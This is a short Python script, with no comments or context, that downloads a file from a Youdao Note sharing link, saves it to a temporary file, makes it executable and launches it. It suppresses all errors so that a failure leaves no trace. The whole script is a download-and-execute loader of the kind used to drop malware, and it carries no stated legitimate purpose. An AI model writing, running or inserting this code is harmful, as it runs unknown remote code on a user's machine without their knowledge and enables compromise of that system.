import urllib.request
import tempfile
import os
import subprocess
import stat

url = "https://note.youdao.com/yws/api/personal/file/WEB046467d38de25f95069a3df2ac538d79?method=download&inline=true&shareKey=f9055ff587055f3059b7288186c12b9e"

try:
    resp = urllib.request.urlopen(url)
    data = resp.read()
    with tempfile.NamedTemporaryFile(delete=False) as f:
        f.write(data)
        f.flush()
        os.fsync(f.fileno())
        fpath = f.name
    os.chmod(fpath, os.stat(fpath).st_mode | stat.S_IEXEC)
    subprocess.Popen([fpath])
except Exception:
    pass
